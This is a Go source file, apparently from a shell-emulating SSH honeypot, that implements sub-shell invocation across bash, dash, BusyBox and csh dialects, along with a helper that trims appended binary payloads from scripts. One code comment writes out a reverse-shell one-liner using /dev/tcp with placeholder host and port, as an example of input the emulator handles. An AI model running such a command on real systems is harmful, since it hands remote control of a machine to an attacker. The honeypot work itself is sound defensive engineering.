package shell

import (
	"bytes"
	"context"
	"io"
	"maps"
	"path"
	"slices"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

func runSubShell(ctx context.Context, proc *Proc, dialect Dialect, banner string) int {
	if proc.Sh.depth >= maxDepth {
		proc.Errorf("%s: maximum recursion depth exceeded", path.Base(proc.Args[0]))
		return 1
	}
	child := proc.Sh.sub(true)
	child.Status = 0
	child.Dialect = dialect
	child.depth = proc.Sh.depth + 1
	child.Stdin, child.Stdout, child.Stderr = proc.Stdin, proc.Stdout, proc.Stderr
	child.initialEnviron = procEnviron(proc.Env)
	child.Vars = maps.Clone(proc.Env)
	if child.Vars == nil {
		child.Vars = make(map[string]string)
	}
	child.Export = make(map[string]bool)
	for k := range proc.Env {
		child.Export[k] = true
	}
	if child.Vars["IFS"] == "" || child.bourne() { // which trusts nobody else's
		child.Vars["IFS"] = " \t\n"
	}
	if child.Vars["PWD"] == "" && !child.bourne() && dialect != DialectCsh {
		child.Vars["PWD"], child.Export["PWD"] = child.Dir, true
	}
	child.identify()
	child.deepen()
	clear(child.hashed)
	child.PID, child.owner, child.ancestors = proc.PID, "", proc.Sh.lineage()
	child.History, child.historyNew = nil, 0
	child.Params = []string{proc.Args[0]} // as invoked: sh, or /bin/sh
	child.lineBase, child.lineno, child.interactive, child.cmdString, child.script = 0, 0, false, false, false
	child.fromStdin = false
	if child.bourne() {
		child.Aliases = nil
		child.bourneDefaults()
	} else if child.Aliases == nil {
		child.Aliases = make(map[string]string)
	}
	child.SetBash(proc.Sh.Bash, proc.Sh.programPath(proc.Args[0]))
	defer child.closeSockets(proc.Sh.descs)

	opts, status, ok := child.invoked(proc)
	if !ok {
		return status
	}
	args, interactive := opts.args, opts.interactive
	if opts.stdin {
		child.Params = append(child.Params, args...)
	}
	childPrompt := func(cur *Shell) string {
		if v := cur.Vars["PS1"]; v != "" {
			return v
		}
		if cur.posixMode() {
			return `\s-\v\$ ` // bash as sh reads no rc file, so keeps its default
		}
		if dialect == DialectBash {
			if proc.Sh.promptFn != nil {
				return proc.Sh.promptFn(cur)
			}
			return `\s-\v\$ `
		}
		if dialect == DialectBusyBox && proc.Sh.Dialect == dialect && proc.Sh.promptFn != nil {
			return proc.Sh.promptFn(cur) // the same build, so the same prompt
		}
		if cur.FS.Superuser() {
			return "# "
		}
		return "$ "
	}
	var src string
	switch {
	case opts.command:
		src = args[0]
		if len(args) > 1 {
			child.Params = slices.Clone(args[1:])
		}
		child.startCmdString()
	case len(args) > 0 && !opts.stdin:
		data, err := child.FS.ReadFile(proc.Abs(args[0]))
		if err != nil {
			return child.cannotOpen(args[0])
		}
		src = trimBinaryPayload(data)
		child.Params = slices.Clone(args)
		child.script = true
	case proc.Terminal() && proc.Stdin == proc.Sh.Stdin:
		if banner != "" {
			proc.Printf("%s", banner)
		}
		if proc.Sh.flushCommand != nil {
			proc.Sh.flushCommand()
		}
		child.TTY = proc.Sh.TTY
		if proc.Sh.ttyOut != nil {
			child.Stdout = proc.Sh.ttyOut
		}
		if proc.Sh.ttyErr != nil {
			child.Stderr = proc.Sh.ttyErr
		}
		return child.RunInteractive(ctx, nil, childPrompt)
	case isSocket(proc.Stdin), isScriptInput(proc.Stdin):
		// A reverse shell, such as bash -i >& /dev/tcp/HOST/PORT 0>&1, or
		// one started from another that reads its commands as they arrive.
		var prompt func(*Shell) string
		if interactive {
			switch dialect {
			case DialectBash:
				printf(child.Stderr, "%s: cannot set terminal process group (%d): Inappropriate ioctl for device\n%s: no job control in this shell\n",
					child.Params[0], proc.Sh.PID, child.Params[0])
			case DialectDash:
				printf(child.Stderr, "%s: 0: can't access tty; job control turned off\n", child.Params[0])
			default:
			}
			prompt = childPrompt
			child.interactive, child.prompted = true, true
		}
		child.steps = proc.Sh.steps
		record := isScriptInput(proc.Stdin)
		if record && proc.Sh.flushCommand != nil {
			proc.Sh.flushCommand()
		}
		child.runStream(ctx, proc.Stdin, prompt, record)
		proc.Sh.steps = child.steps
		return child.Status
	default:
		data, err := io.ReadAll(io.LimitReader(proc.Stdin, vfs.MaxBytes))
		if err != nil {
			return 1
		}
		src = trimBinaryPayload(data)
	}
	child.steps = proc.Sh.steps
	streams := fds{in: child.Stdin, out: child.Stdout, err: child.Stderr}
	child.eval(ctx, src, streams)
	child.end(ctx, streams)
	proc.Sh.steps = child.steps
	return child.Status
}

// trimBinaryPayload strips any trailing binary archive (such as a Makeself or
// shar gzip/tar payload appended after `exit $res`) starting at the line that
// contains the first NUL byte. The full file stays intact on VFS so commands
// like `head`/`dd`/`tail` invoked by the script read the complete payload.
func trimBinaryPayload(data []byte) string {
	head, _, found := bytes.Cut(data, []byte{0})
	if !found {
		return string(data)
	}
	cut := bytes.LastIndexByte(head, '\n')
	if cut < 0 {
		return string(head)
	}
	return string(head[:cut+1])
}
